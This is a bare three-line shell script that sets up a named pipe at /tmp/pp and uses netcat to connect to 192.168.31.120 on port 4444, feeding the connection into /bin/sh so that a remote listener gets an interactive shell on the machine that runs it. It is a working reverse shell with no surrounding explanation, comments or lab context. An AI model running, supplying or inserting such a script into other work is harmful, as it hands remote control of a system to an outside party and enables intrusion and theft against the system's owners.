#!/bin/sh
rm -f /tmp/pp; mkfifo /tmp/pp
nc 192.168.31.120 4444 0</tmp/pp | /bin/sh 2>&1 >/tmp/pp
